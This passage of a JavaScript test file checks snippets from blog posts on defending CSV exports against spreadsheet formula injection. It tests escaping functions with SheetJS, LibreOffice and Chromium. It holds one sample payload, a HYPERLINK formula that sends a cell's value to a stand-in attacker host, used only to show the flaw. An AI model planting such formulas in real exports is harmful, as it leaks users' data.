= {}) {\n  const groups = new Map();\n  // Errors you add yourself may come in any order, so sort a copy first.\n  const sorted = [...errors]\n    .sort((a, b) => a.rowNumber - b.rowNumber || a.columnIndex - b.columnIndex);\n  for (const e of sorted) {\n    const key = `${e.columnIndex} ${e.message}`;\n    // A group keeps its first error's fields: that cell is the example.\n    if (!groups.has(key)) groups.set(key, { ...e, rows: [] });\n    const rows = groups.get(key).rows;\n    // A cell reported twice with the same message counts once.\n    if (rows[rows.length - 1] !== e.rowNumber) rows.push(e.rowNumber);\n  }\n  return [...groups.values()]\n    .sort((a, b) => a.rowNumber - b.rowNumber || a.columnIndex - b.columnIndex)\n    .map((g) => {\n      const letter = columnLetter(g.columnIndex);\n      const ranges = rowRanges(g.rows);\n      const shown = ranges.slice(0, maxRanges);\n      const address = ({ from, to }) =>\n        from === to ? `${letter}${from}` : `${letter}${from}:${letter}${to}`;\n      let where = shown.map(address).join(\", \");\n      const listed = shown.reduce((sum, { from, to }) => sum + to - from + 1, 0);\n      if (g.rows.length > listed) where += ` and ${g.rows.length - listed} more cells`;\n      const details = [];\n      if (g.rows.length > 1) details.push(`${g.rows.length} cells`);\n      if (g.value !== \"\") {\n        const example = g.rows.length > 1\n          ? `${g.cell} is ${quoteValue(g.value)}`\n          : quoteValue(g.value);\n        details.push(g.note ? `${example}, ${g.note}` : example);\n      }\n      const extra = details.length ? ` (${details.join(\"; \")})` : \"\";\n      return `${g.label} ${g.message}: ${where}${extra}`;\n    });\n}", "// The rows your CSV or Excel parser returned, one array per row, blank rows kept.\nconst rows = [\n  [\"Name\", \"Email\", \"Signup date\", \"Seats\"],\n  [\"Yui Tanaka\", \"yui@example.jp\", \"2026-01-05\", \"3\"],\n  [\"Ken Mori\", \"ken@example\", \"2026-02-31\", \"2\"],\n  [\"\", \"ana@example.com\", \"2026-03-01\", \"0\"],\n  [\"Ana Silva\", \"Ana@Example.com\", \"31/03/2026\", \"1.5\"],\n  [],\n  [\"Lee Chen\", \"lee@example.com\", \"\", \"\"],\n  [\"Bo Berg\", \"bo@example.com\", \"2026-13-01\", \"12000\"],\n];\n// From your column mapping step: the field \"email\" is in index 1 of each row.\nconst columns = { name: 0, email: 1, signupDate: 2, seats: 3 };\n\nconst result = validateRows(rows, 0, columns, FIELDS);\nconst lines = [...result.fileErrors, ...summarizeErrors(result.errors)];\nif (result.moreErrors) {\n  const n = result.moreErrors;\n  lines.push(`${n} more ${n === 1 ? \"problem was\" : \"problems were\"} found but not listed.`);\n}\n// result.valid: [{ rowNumber: 2, data: {...} }, { rowNumber: 7, data: {...} }]\n// Show `lines` as plain text (for example with textContent): they contain\n// text from the user's file.", "Email is not an email address: B3 (\"ken@example\")\nSignup date is not a real date: C3, C8 (2 cells; C3 is \"2026-02-31\")\nName is empty: A4\nSeats must be between 1 and 10,000: D4, D8 (2 cells; D4 is \"0\")\nEmail is a duplicate: B5 (\"Ana@Example.com\", first seen in B4)\nSignup date is not a date in the form YYYY-MM-DD: C5 (\"31/03/2026\")\nSeats is not a whole number: D5 (\"1.5\")", "// For a grid: the messages for each cell, by address. Mark these cells.\n// Errors past maxErrors are not here: raise it if every bad cell must show.\nconst messagesByCell = new Map();\nfor (const e of result.errors) {\n  const text = `${e.label} ${e.message}${e.note ? ` (${e.note})` : \"\"}`;\n  messagesByCell.set(e.cell, [...(messagesByCell.get(e.cell) ?? []), text]);\n}\nmessagesByCell.get(\"B5\"); // ['Email is a duplicate (first seen in B4)']\nmessagesByCell.has(\"A2\"); // false", "// With SheetJS: rows and origin from one worksheet.\nconst range = XLSX.utils.decode_range(sheet[\"!ref\"]);\nconst rows = XLSX.utils.sheet_to_json(sheet, { header: 1, blankrows: true });\nconst origin = { row: range.s.r, col: range.s.c }; // B3 -> { row: 2, col: 1 }\nconst result = validateRows(rows, 0, columns, FIELDS, { origin });"]) assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
});
}

// --- blog/escape-csv-formula-injection-javascript ---
{
// First characters that make a spreadsheet read a cell as a formula,
// from OWASP's list: = + - @, tab and carriage return.
const FORMULA_START = /^[=+\-@\t\r]/;

// Puts a single quote in front of text that could be read as a formula.
// Text that already starts with a quote gets one too, so that
// unescapeFormula (step 3) can always undo this exactly.
function escapeFormula(text) {
  return FORMULA_START.test(text) || text.startsWith("'") ? "'" + text : text;
}

// One value to one CSV field. Strings are escaped. Finite numbers are
// written as JavaScript prints them, so -5 stays a number. Anything else
// throws: convert dates and booleans to text yourself, in the format
// your users expect.
function csvField(value) {
  let text;
  if (value === null || value === undefined) text = "";
  else if (typeof value === "string") text = escapeFormula(value);
  else if (typeof value === "number" && Number.isFinite(value)) text = String(value);
  else throw new TypeError("Cannot write a value of type " + typeof value + " to CSV");
  // Quote every field and double the quotes inside it, so a separator,
  // quote or line break in the value cannot start a new cell.
  return '"' + text.replaceAll('"', '""') + '"';
}

function toCsv(rows, separator = ",") {
  if (![",", ";", "\t", "|"].includes(separator)) throw new RangeError("Use , ; tab or |");
  // Every row ends with CRLF, so no rows give an empty file.
  return rows.map((row) => row.map(csvField).join(separator) + "\r\n").join("");
}

// Undoes escapeFormula. Use it only on files your own toCsv wrote:
// in other files, a leading quote may be part of the data.
function unescapeFormula(text) {
  const rest = text.slice(1);
  return text.startsWith("'") && (FORMULA_START.test(rest) || rest.startsWith("'")) ? rest : text;
}

const fiSrc = "// First characters that make a spreadsheet read a cell as a formula,\n// from OWASP's list: = + - @, tab and carriage return.\nconst FORMULA_START = /^[=+\\-@\\t\\r]/;\n\n// Puts a single quote in front of text that could be read as a formula.\n// Text that already starts with a quote gets one too, so that\n// unescapeFormula (step 3) can always undo this exactly.\nfunction escapeFormula(text) {\n  return FORMULA_START.test(text) || text.startsWith(\"'\") ? \"'\" + text : text;\n}\n" + "\n" + "// One value to one CSV field. Strings are escaped. Finite numbers are\n// written as JavaScript prints them, so -5 stays a number. Anything else\n// throws: convert dates and booleans to text yourself, in the format\n// your users expect.\nfunction csvField(value) {\n  let text;\n  if (value === null || value === undefined) text = \"\";\n  else if (typeof value === \"string\") text = escapeFormula(value);\n  else if (typeof value === \"number\" && Number.isFinite(value)) text = String(value);\n  else throw new TypeError(\"Cannot write a value of type \" + typeof value + \" to CSV\");\n  // Quote every field and double the quotes inside it, so a separator,\n  // quote or line break in the value cannot start a new cell.\n  return '\"' + text.replaceAll('\"', '\"\"') + '\"';\n}\n\nfunction toCsv(rows, separator = \",\") {\n  if (![\",\", \";\", \"\\t\", \"|\"].includes(separator)) throw new RangeError(\"Use , ; tab or |\");\n  // Every row ends with CRLF, so no rows give an empty file.\n  return rows.map((row) => row.map(csvField).join(separator) + \"\\r\\n\").join(\"\");\n}\n" + "\n" + "// Undoes escapeFormula. Use it only on files your own toCsv wrote:\n// in other files, a leading quote may be part of the data.\nfunction unescapeFormula(text) {\n  const rest = text.slice(1);\n  return text.startsWith(\"'\") && (FORMULA_START.test(rest) || rest.startsWith(\"'\")) ? rest : text;\n}\n";
const fiX = require(process.env.XLSX_MODULE || "xlsx");
const fiRead = (csv) => { const wb = fiX.read(csv, { type: "string" }); return wb.Sheets[wb.SheetNames[0]]; };
const fiStrings = ["", "'", "''", "'hi", "''=x", "=1+2", "+1", "-", "-5", "@", "@SUM(A1)", "\t", "\t=1", "\r=1+2", "\n=1", " =1+2",
  "O'Brien", "Ana, =1+2", 'Say "hi"', "a\nb", "＝1+2", "plain", "'=1+2", "=", "x'"];

ok("fi: the problem lines give what the comments say", () => {
  const csv = new Function("// A naive export: each value goes into the file as the user typed it.\nconst rows = [[\"Name\", \"Note\"], [\"Ana\", \"=1+2\"]];\nconst csv = rows.map((row) => row.join(\",\")).join(\"\\r\\n\");\n// Name,Note\n// Ana,=1+2\n" + "\nreturn csv;")();
  const want = "// A naive export: each value goes into the file as the user typed it.\nconst rows = [[\"Name\", \"Note\"], [\"Ana\", \"=1+2\"]];\nconst csv = rows.map((row) => row.join(\",\")).join(\"\\r\\n\");\n// Name,Note\n// Ana,=1+2\n".split("\n").filter((l) => /^\/\/ (Name|Ana)/.test(l)).map((l) => l.slice(3));
  assert.strictEqual(csv, want.join("\r\n"));
  assert.strictEqual(fiRead(csv).B2.f, "1+2");
});
ok("fi: SheetJS snippet gives what the comments say", () => {
  const src = "import * as XLSX from \"xlsx\";\n\nconst csv = 'Note\\r\\n=1+2\\r\\n\"=1+2\"\\r\\n\"\\'=1+2\"\\r\\n';\nconst sheet = XLSX.read(csv, { type: \"string\" }).Sheets.Sheet1;\nsheet.A2.f; // \"1+2\": read as a formula\nsheet.A3.f; // \"1+2\": the quotes did not change that\nsheet.A4;   // { t: \"s\", v: \"'=1+2\" }: text, no formula\n".replace('import * as XLSX from "xlsx";\n', "");
  const body = src.replace(/\nsheet\.A2\.f;.*\nsheet\.A3\.f;.*\nsheet\.A4; .*\n?$/, "\nreturn sheet;");
  assert.notStrictEqual(body, src);
  const sheet = new Function("XLSX", body)(fiX);
  console.log("  (SheetJS " + fiX.version + ") " + JSON.stringify([sheet.A2, sheet.A3, sheet.A4]));
  assert.strictEqual(sheet.A2.f, "1+2");
  assert.strictEqual(sheet.A3.f, "1+2");
  assert.strictEqual(sheet.A4.t, "s"); assert.strictEqual(sheet.A4.v, "'=1+2"); assert.strictEqual(sheet.A4.f, undefined);
  // The Limits section: 0.18.5 keeps no value, so sheet_to_json gives an empty cell; 0.20.3 keeps the text.
  const rows = fiX.utils.sheet_to_json(sheet, { header: 1, defval: null });
  if (fiX.version === "0.18.5") {
    for (const c of [sheet.A2, sheet.A3]) assert.strictEqual(c.v, undefined);
    assert.deepStrictEqual(rows.slice(1, 3), [[null], [null]]);
  } else {
    assert.strictEqual(fiX.version, "0.20.3");
    for (const c of [sheet.A2, sheet.A3]) { assert.strictEqual(c.t, "s"); assert.strictEqual(c.v, "=1+2"); }
    assert.deepStrictEqual(rows.slice(1, 3), [["=1+2"], ["=1+2"]]);
  }
});
ok("fi: escapeFormula and unescapeFormula", () => {
  for (const t of fiStrings) {
    assert.strictEqual(unescapeFormula(escapeFormula(t)), t, JSON.stringify(t));
    const e = escapeFormula(t);
    assert(!/^[=+\-@\t\r]/.test(e), JSON.stringify(t));
    assert.strictEqual(e === t, !/^[=+\-@\t\r']/.test(t), JSON.stringify(t));
  }
  // Random strings over the risky characters round-trip too.
  const chars = ["=", "+", "-", "@", "\t", "\r", "'", "a", " ", '"', ","];
  let seed = 7;
  for (let i = 0; i < 5000; i++) {
    let t = "";
    const len = i % 6;
    for (let j = 0; j < len; j++) { seed = (seed * 1103515245 + 12345) % 2147483648; t += chars[seed % chars.length]; }
    assert.strictEqual(unescapeFormula(escapeFormula(t)), t, JSON.stringify(t));
  }
  // unescapeFormula leaves text alone that escapeFormula would not have written.
  for (const t of ["'hi", "'", "O'Brien", "plain"]) assert.strictEqual(unescapeFormula(t), t);
});
ok("fi: a stricter FORMULA_START still round-trips", () => {
  const src = fiSrc.replace("const FORMULA_START = /^[=+\\-@\\t\\r]/;", "const FORMULA_START = /^[=+\\-@\\t\\r\\n \\u00a0\\uff1d]/;");
  assert.notStrictEqual(src, fiSrc);
  const [esc, unesc] = new Function(src + "\nreturn [escapeFormula, unescapeFormula];")();
  for (const t of [...fiStrings, "\n=1", " =1", "\u00a0=1", "\uff1d1", "' =1"]) assert.strictEqual(unesc(esc(t)), t, JSON.stringify(t));
  assert.strictEqual(esc(" =1"), "' =1");
});
ok("fi: table rows give what the post says", () => {
  const rows = [["\"=1+2\"", "\"\\\"'=1+2\\\"\"", "\"=1+2\"", "\"'=1+2\""], ["\"@SUM(A1)\"", "\"\\\"'@SUM(A1)\\\"\"", "\"@SUM(A1)\"", "\"'@SUM(A1)\""], ["\"+81 3 1234 5678\"", "\"\\\"'+81 3 1234 5678\\\"\"", "\"+81 3 1234 5678\"", "\"'+81 3 1234 5678\""], ["\"-5\"", "\"\\\"'-5\\\"\"", "\"-5\" (string)", "\"'-5\""], ["-5", "\"\\\"-5\\\"\"", "-5 (number)", "\"-5\""], ["\"\\t=1+2\"", "\"\\\"'\\t=1+2\\\"\"", "\"\\t=1+2\"", "\"'\\t=1+2\""], ["\"\\r=1+2\"", "\"\\\"'\\r=1+2\\\"\"", "\"\\r=1+2\"", "\"'\\r=1+2\""], ["\"'hi\"", "\"\\\"''hi\\\"\"", "\"'hi\"", "\"''hi\""], ["\"O'Brien\"", "\"\\\"O'Brien\\\"\"", "\"O'Brien\"", "\"O'Brien\""], ["\"Ana, =1+2\"", "\"\\\"Ana, =1+2\\\"\"", "\"Ana, =1+2\"", "\"Ana, =1+2\""], ["\"Say \\\"hi\\\"\"", "\"\\\"Say \\\"\\\"hi\\\"\\\"\\\"\"", "'Say \"hi\"'", "\"Say \"\"hi\"\"\""], ["\" =1+2\"", "\"\\\" =1+2\\\"\"", "\" =1+2\"", "\" =1+2\""], ["null", "\"\\\"\\\"\"", "null", "\"\""], ["NaN", "\"TypeError\"", "NaN (number)", "throws TypeError"], ["true", "\"TypeError\"", "true", "throws TypeError"]];
  for (const [rawValue, rawField, shownValue, shownField] of rows) {
    const value = rawValue === "NaN" ? NaN : JSON.parse(rawValue);
    const field = JSON.parse(rawField);
    const show = (s) => s.replace(/\t/g, "\\t").replace(/\r/g, "\\r");
    if (field === "TypeError") {
      assert.throws(() => csvField(value), TypeError, rawValue);
      assert.strictEqual(shownField, "throws TypeError");
    } else {
      assert.strictEqual(csvField(value), field, rawValue);
      assert.strictEqual(shownField, show(field), rawValue);
    }
    if (typeof value === "string") assert(shownValue.startsWith(show(JSON.stringify(value))) || shownValue === "'" + value + "'", shownValue);
    else assert(shownValue.startsWith(String(value)), shownValue);
  }
});
ok("fi: example prints what the comments say", () => {
  const src = "const rows = [\n  [\"Name\", \"Note\", \"Balance\"],\n  [\"Ana\", \"=1+2\", -5],\n  [\"Ben\", \"+81 3 1234 5678\", 12.5],\n  [\"Cy\", 'Said \"hi\", then left', null],\n];\nconsole.log(toCsv(rows));\n// \"Name\",\"Note\",\"Balance\"\n// \"Ana\",\"'=1+2\",\"-5\"\n// \"Ben\",\"'+81 3 1234 5678\",\"12.5\"\n// \"Cy\",\"Said \"\"hi\"\", then left\",\"\"\n";
  const lines = [];
  new Function("toCsv", "console", src)(toCsv, { log: (...a) => lines.push(a.join(" ")) });
  const want = src.split("\n").filter((l) => l.startsWith('// "')).map((l) => l.slice(3));
  assert.strictEqual(want.length, 4);
  assert.strictEqual(lines.length, 1);
  assert.strictEqual(lines[0], want.join("\r\n") + "\r\n");
});
ok("fi: asNumber gives what the comments say", () => {
  const src = "// For numeric columns only. Amounts often arrive as strings, for example\n// from a DECIMAL column. Convert one only when it is a finite number that\n// prints back as the same text, so no digits are lost; otherwise keep the\n// string (it is then escaped like any other text).\nfunction asNumber(text) {\n  const n = Number(text);\n  return Number.isFinite(n) && String(n) === text ? n : text;\n}\n\nasNumber(\"-12.5\");                // -12.5\nasNumber(\"-12.50\");               // \"-12.50\" (would print as -12.5)\nasNumber(\"12345678901234567890\"); // \"12345678901234567890\" (too many digits)\nasNumber(\"Infinity\");             // \"Infinity\" (not finite)\n";
  const asNumber = new Function(src.split("\n\n")[0] + "\nreturn asNumber;")();
  const lines = src.split("\n").filter((l) => l.startsWith("asNumber("));
  assert.strictEqual(lines.length, 4);
  for (const l of lines) {
    const [, arg, want] = l.match(/^asNumber\(("[^"]*")\);\s+\/\/ (\S+)/);
    assert.deepStrictEqual(asNumber(JSON.parse(arg)), JSON.parse(want), l);
  }
  for (const t of ["0", "-0", "1e21", "007", " 5", "5 ", "", "0x10", "Infinity", "NaN", "-5"]) {
    const v = asNumber(t);
    if (typeof v === "number") assert.strictEqual(String(v), t);
    else assert.strictEqual(v, t);
  }
  assert.strictEqual(asNumber("-5"), -5);
  for (const t of ["Infinity", "-Infinity", "NaN", "1e999"]) { assert.strictEqual(asNumber(t), t); assert.strictEqual(csvField(asNumber(t)), csvField(t)); }
  assert.strictEqual(asNumber("007"), "007");
  assert.strictEqual(asNumber(""), "");
});
ok("fi: SheetJS converts strings that look like numbers unless raw: true", () => {
  const sheet = fiRead(toCsv([["0012", "TRUE"]]));
  const def = fiX.utils.sheet_to_json(sheet, { header: 1 })[0];
  assert.strictEqual(def[0], 12);
  assert.strictEqual(def[1], true);
  const wb = fiX.read(toCsv([["0012", "TRUE"]]), { type: "string", raw: true });
  assert.deepStrictEqual(fiX.utils.sheet_to_json(wb.Sheets[wb.SheetNames[0]], { header: 1 })[0], ["0012", "TRUE"]);
  // A CRLF inside a field: SheetJS 0.18.5 gives LF, 0.20.3 keeps CRLF.
  assert.strictEqual(fiRead(toCsv([["a\r\nb"]])).A1.v, fiX.version === "0.18.5" ? "a\nb" : "a\r\nb");
});
ok("fi: csvField rejects what it cannot write", () => {
  assert.throws(() => csvField(Object.create(null)), /type object/);
  for (const sep of ['"', "'", "\r", "\n", ",,", "", " ", ":", "=", "\u00a0", 0, null]) assert.throws(() => toCsv([["a"]], sep), RangeError);
  for (const sep of [",", ";", "\t", "|"]) assert.strictEqual(toCsv([["a", "b"]], sep), '"a"' + sep + '"b"\r\n');
  for (const v of [true, false, NaN, Infinity, -Infinity, {}, [], new Date(0), 1n, () => 1]) assert.throws(() => csvField(v), TypeError);
  assert.throws(() => toCsv([["ok", true]]), TypeError);
  assert.strictEqual(csvField(undefined), '""');
  assert.strictEqual(csvField(-0), '"0"');
  // The text of a finite number has only digits, "-", "+", "." and "e".
  for (const n of [0, -5, 12.5, 1e21, -1e-7, 5e-324, Number.MAX_VALUE, -Number.MAX_VALUE, 0.1 + 0.2, -123456789.123]) assert.match(String(n), /^[0-9.e+-]+$/);
  let seed = 3;
  for (let i = 0; i < 2000; i++) { seed = (seed * 1103515245 + 12345) % 2147483648; const n = (seed / 2147483648 - 0.5) * 10 ** ((seed % 600) - 300); assert.match(String(n), /^[0-9.e+-]+$/); }
  assert.strictEqual(csvField(1e21), '"1e+21"');
  assert.strictEqual(csvField(-1e-7), '"-1e-7"');
  assert.strictEqual(toCsv([]), "");
  assert.strictEqual(toCsv([[]]), "\r\n");
});
ok("fi: SheetJS reads toCsv output back as the same cells, never as formulas", () => {
  const values = [...fiStrings, -5, 0, 12.5, -1e-7, 1e21, null];
  const rows = [];
  for (let i = 0; i < values.length; i += 4) rows.push(values.slice(i, i + 4));
  for (const sep of [",", ";", "\t", "|"]) {
    const wb = fiX.read(toCsv(rows, sep), { type: "string", FS: sep });
    const sheet = wb.Sheets[wb.SheetNames[0]];
    for (const [addr, cell] of Object.entries(sheet)) if (addr[0] !== "!") assert.strictEqual(cell.f, undefined, sep + " " + addr);
    const back = fiX.utils.sheet_to_json(sheet, { header: 1, defval: null, raw: true, blankrows: true });
    rows.forEach((row, r) => row.forEach((v, c) => {
      const got = back[r][c];
      if (typeof v === "number") assert.strictEqual(got, v, sep + " " + v);
      else if (v === null || v === "") assert(got === null || got === "", sep + " " + JSON.stringify(v) + " " + JSON.stringify(got));
      else assert.strictEqual(unescapeFormula(String(got)), v, sep + " " + JSON.stringify(v) + " -> " + JSON.stringify(got));
    }));
  }
});
ok("fi: LibreOffice Calc reads the CSV as the post says", () => {
  const { execFileSync } = require("child_process");
  const fs = require("fs"), os = require("os"), path = require("path");
  let version;
  try { version = execFileSync("soffice", ["--version"], { encoding: "utf8" }).trim(); }
  catch (e) { if (process.env.CI) throw e; console.log("SKIP fi libreoffice (no soffice)"); return; }
  console.log("  (" + version + ")");
  const cmd = "# Open export.csv the way LibreOffice Calc does with \"Evaluate formulas\"\n# on, and save the result as export.xlsx so you can inspect the cells.\nsoffice --headless --infilter=\"CSV:44,34,76,1\" --convert-to xlsx export.csv\n".split("\n").find((l) => l.startsWith("soffice "));
  const filter = cmd.match(/--infilter="([^"]+)"/)[1];
  assert.strictEqual(cmd, 'soffice --headless --infilter="' + filter + '" --convert-to xlsx export.csv');
  const convert = (csv, infilter) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "fi-lo-"));
    fs.writeFileSync(path.join(dir, "export.csv"), csv);
    execFileSync("soffice", ["-env:UserInstallation=file://" + dir + "/profile", "--headless", "--infilter=" + infilter,
      "--convert-to", "xlsx", "--outdir", dir, path.join(dir, "export.csv")], { stdio: "ignore", timeout: 120000 });
    const wb = fiX.read(fs.readFileSync(path.join(dir, "export.xlsx")));
    fs.rmSync(dir, { recursive: true, force: true });
    return wb.Sheets[wb.SheetNames[0]];
  };
  const note = new Function("// A note a user could type into your app. Opened as a formula, the cell\n// shows a \"Details\" link whose address carries the value of cell A1.\nconst note = '=HYPERLINK(\"https://attacker.example/?d=\"&A1,\"Details\")';\n" + "\nreturn note;")();
  const risky = ["=1+2", "+1+2", "-1+2", "@SUM(1)", "\t=1+2", "'hello", "-5", note];
  // Column A: written naively but quoted; column B: written by toCsv; last row: naive and unquoted.
  const csv = risky.map((t) => '"' + t.replaceAll('"', '""') + '",' + csvField(t)).join("\r\n") + "\r\n=1+2,\r\n";
  const cell = (s, a) => ({ t: s[a].t, v: s[a].v, f: s[a].f });
  const plain = convert(csv, filter);
  // Evaluate formulas on: a quoted "=1+2" is still a formula showing 3; so is an unquoted one.
  assert.deepStrictEqual(cell(plain, "A1"), { t: "n", v: 3, f: "1+2" });
  assert.deepStrictEqual(cell(plain, "A" + (risky.length + 1)), { t: "n", v: 3, f: "1+2" });
  // In this version only "=" started a formula: + - @ and tab stayed text, "-5" became a number.
  for (let i = 1; i < 7; i++) assert.strictEqual(plain["A" + (i + 1)].f, undefined, risky[i]);
  // The payload: a formula that reads A1 and builds a link from it.
  assert.match(plain.A8.f, /^HYPERLINK\("https:\/\/attacker\.example\/\?d="&A1,"Details"\)$/);
  console.log("  payload cell: " + JSON.stringify(cell(plain, "A8")));
  assert.deepStrictEqual(cell(plain, "A7"), { t: "n", v: -5, f: undefined });
  // toCsv output: never a formula, and the added quote is part of the cell text.
  risky.forEach((t, i) => assert.deepStrictEqual(cell(plain, "B" + (i + 1)), { t: "s", v: escapeFormula(t), f: undefined }, t));
  // Evaluate formulas off (token 13 false): no formulas at all.
  const off = convert(csv, filter + ",,0,false,false,false,false,false,false,false");
  for (const [a, c] of Object.entries(off)) if (a[0] !== "!") assert.strictEqual(c.f, undefined, "off " + a);
  // Quoted field as text (token 7 true): quoted cells stay text, the unquoted one is still a formula.
  const quoted = convert(csv, filter + ",,0,true");
  assert.deepStrictEqual(cell(quoted, "A1"), { t: "s", v: "=1+2", f: undefined });
  assert.strictEqual(quoted["A" + (risky.length + 1)].f, "1+2");
});
ok("fi: SheetJS writes strings from aoa_to_sheet as text in .xlsx", () => {
  const ws = fiX.utils.aoa_to_sheet([["=1+2", "@SUM(A1)", "-5"]]);
  const wb = fiX.utils.book_new();
  fiX.utils.book_append_sheet(wb, ws, "S");
  const back = fiX.read(fiX.write(wb, { type: "buffer", bookType: "xlsx" })).Sheets.S;
  for (const [a, v] of [["A1", "=1+2"], ["B1", "@SUM(A1)"], ["C1", "-5"]]) {
    assert.strictEqual(back[a].t, "s"); assert.strictEqual(back[a].v, v); assert.strictEqual(back[a].f, undefined);
  }
});
ok("fi: same results in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP fi chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage();
    const rows = [fiStrings, [-5, 12.5, null, 1e21]];
    const got = await page.evaluate(([src, rows]) => {
      const f = new Function(src + "\nreturn [toCsv, escapeFormula, unescapeFormula];")();
      return [f[0](rows), f[0](rows, ";"), rows[0].map((t) => f[2](f[1](t)))];
    }, [fiSrc, rows]);
    assert.deepStrictEqual(got, [toCsv(rows), toCsv(rows, ";"), fiStrings]);
  } finally { await browser.close(); }
});
ok("fi: downloadCsv saves the exact text in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP fi download (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage({ acceptDownloads: true });
    const rows = [["Name", "Note"], ["Ana", "=1+2"], ["Bo", "Caf\u00e9 \"x\""], ["Cy", -5]];
    const [download] = await Promise.all([
      page.waitForEvent("download"),
      page.evaluate(([src, dl, rows]) => { new Function("rows", src + "\n" + dl)(rows); }, [fiSrc, "// Browser only: save the text from toCsv as a file.\nfunction downloadCsv(csv, filename) {\n  const blob = new Blob([csv], { type: \"text/csv;charset=utf-8\" });\n  const url = URL.createObjectURL(blob);\n  const link = document.createElement(\"a\");\n  link.href = url;\n  link.download = filename;\n  link.click();\n  // Release the blob after the click has started the download.\n  setTimeout(() => URL.revokeObjectURL(url), 0);\n}\n\ndownloadCsv(toCsv(rows), \"export.csv\");\n", rows]),
    ]);
    assert.strictEqual(download.suggestedFilename(), "export.csv");
    const fs = require("fs");
    const got = fs.readFileSync(await download.path(), "utf8");
    assert.strictEqual(got, toCsv(rows));
  } finally { await browser.close(); }
});
ok("fi: snippets have no invisible or non-ASCII characters", () => {
  for (const s of ["// A naive export: each value goes into the file as the user typed it.\nconst rows = [[\"Name\", \"Note\"], [\"Ana\", \"=1+2\"]];\nconst csv = rows.map((row) => row.join(\",\")).join(\"\\r\\n\");\n// Name,Note\n// Ana,=1+2\n", "// First characters that make a spreadsheet read a cell as a formula,\n// from OWASP's list: = + - @, tab and carriage return.\nconst FORMULA_START = /^[=+\\-@\\t\\r]/;\n\n// Puts a single quote in front of text that could be read as a formula.\n// Text that already starts with a quote gets one too, so that\n// unescapeFormula (step 3) can always undo this exactly.\nfunction escapeFormula(text) {\n  return FORMULA_START.test(text) || text.startsWith(\"'\") ? \"'\" + text : text;\n}\n", "// One value to one CSV field. Strings are escaped. Finite numbers are\n// written as JavaScript prints them, so -5 stays a number. Anything else\n// throws: convert dates and booleans to text yourself, in the format\n// your users expect.\nfunction csvField(value) {\n  let text;\n  if (value === null || value === undefined) text = \"\";\n  else if (typeof value === \"string\") text = escapeFormula(value);\n  else if (typeof value === \"number\" && Number.isFinite(value)) text = String(value);\n  else throw new TypeError(\"Cannot write a value of type \" + typeof value + \" to CSV\");\n  // Quote every field and double the quotes inside it, so a separator,\n  // quote or line break in the value cannot start a new cell.\n  return '\"' + text.replaceAll('\"', '\"\"') + '\"';\n}\n\nfunction toCsv(rows, separator = \",\") {\n  if (![\",\", \";\", \"\\t\", \"|\"].includes(separator)) throw new RangeError(\"Use , ; tab or |\");\n  // Every row ends with CRLF, so no rows give an empty file.\n  return rows.map((row) => row.map(csvField).join(separator) + \"\\r\\n\").join(\"\");\n}\n", "const rows = [\n  [\"Name\", \"Note\", \"Balance\"],\n  [\"Ana\", \"=1+2\", -5],\n  [\"Ben\", \"+81 3 1234 5678\", 12.5],\n  [\"Cy\", 'Said \"hi\", then left', null],\n];\nconsole.log(toCsv(rows));\n// \"Name\",\"Note\",\"Balance\"\n// \"Ana\",\"'=1+2\",\"-5\"\n// \"Ben\",\"'+81 3 1234 5678\",\"12.5\"\n// \"Cy\",\"Said \"\"hi\"\", then left\",\"\"\n", "// Undoes escapeFormula. Use it only on files your own toCsv wrote:\n// in other files, a leading quote may be part of the data.\nfunction unescapeFormula(text) {\n  const rest = text.slice(1);\n  return text.startsWith(\"'\") && (FORMULA_START.test(rest) || rest.startsWith(\"'\")) ? rest : text;\n}\n", "import * as XLSX from \"xlsx\";\n\nconst csv = 'Note\\r\\n=1+2\\r\\n\"=1+2\"\\r\\n\"\\'=1+2\"\\r\\n';\nconst sheet = XLSX.read(csv, { type: \"string\" }).Sheets.Sheet1;\nsheet.A2.f; // \"1+2\": read as a formula\nsheet.A3.f; // \"1+2\": the quotes did not change that\nsheet.A4;   // { t: \"s\", v: \"'=1+2\" }: text, no formula\n", "// For numeric columns only. Amounts often arrive as strings, for example\n// from a DECIMAL column. Convert one only when it is a finite number that\n// prints back as the same text, so no digits are lost; otherwise keep the\n// string (it is then escaped like any other text).\nfunction asNumber(text) {\n  const n = Number(text);\n  return Number.isFinite(n) && String(n) === text ? n : text;\n}\n\nasNumber(\"-12.5\");                // -12.5\nasNumber(\"-12.50\");               // \"-12.50\" (would print as -12.5)\nasNumber(\"12345678901234567890\"); // \"12345678901234567890\" (too many digits)\nasNumber(\"Infinity\");             // \"Infinity\" (not finite)\n", "# Open export.csv the way LibreOffice Calc does with \"Evaluate formulas\"\n# on, and save the result as export.xlsx so you can inspect the cells.\nsoffice --headless --infilter=\"CSV:44,34,76,1\" --convert-to xlsx export.csv\n", "// A note a user could type into your app. Opened as a formula, the cell\n// shows a \"Details\" link whose address carries the value of cell A1.\nconst note = '=HYPERLINK(\"https://attacker.example/?d=\"&A1,\"Details\")';\n", "// Browser only: save the text from toCsv as a file.\nfunction downloadCsv(csv, filename) {\n  const blob = new Blob([csv], { type: \"text/csv;charset=utf-8\" });\n  const url = URL.createObjectURL(blob);\n  const link = document.createElement(\"a\");\n  link.href = url;\n  link.download = filename;\n  link.click();\n  // Release the blob after the click has started the download.\n  setTimeout(() => URL.revokeObjectURL(url), 0);\n}\n\ndownloadCsv(toCsv(rows), \"export.csv\");\n"]) assert(/^[\x0a\x20-\x7e]*$/.test(s));
});
}

// --- blog/csv-export-excel-bom-leading-zeros-javascript ---
{
const xlX = require(process.env.XLSX_MODULE || "xlsx");
const xlFs = require("fs");
const xlOs = require("os");
const xlPath = require("path");
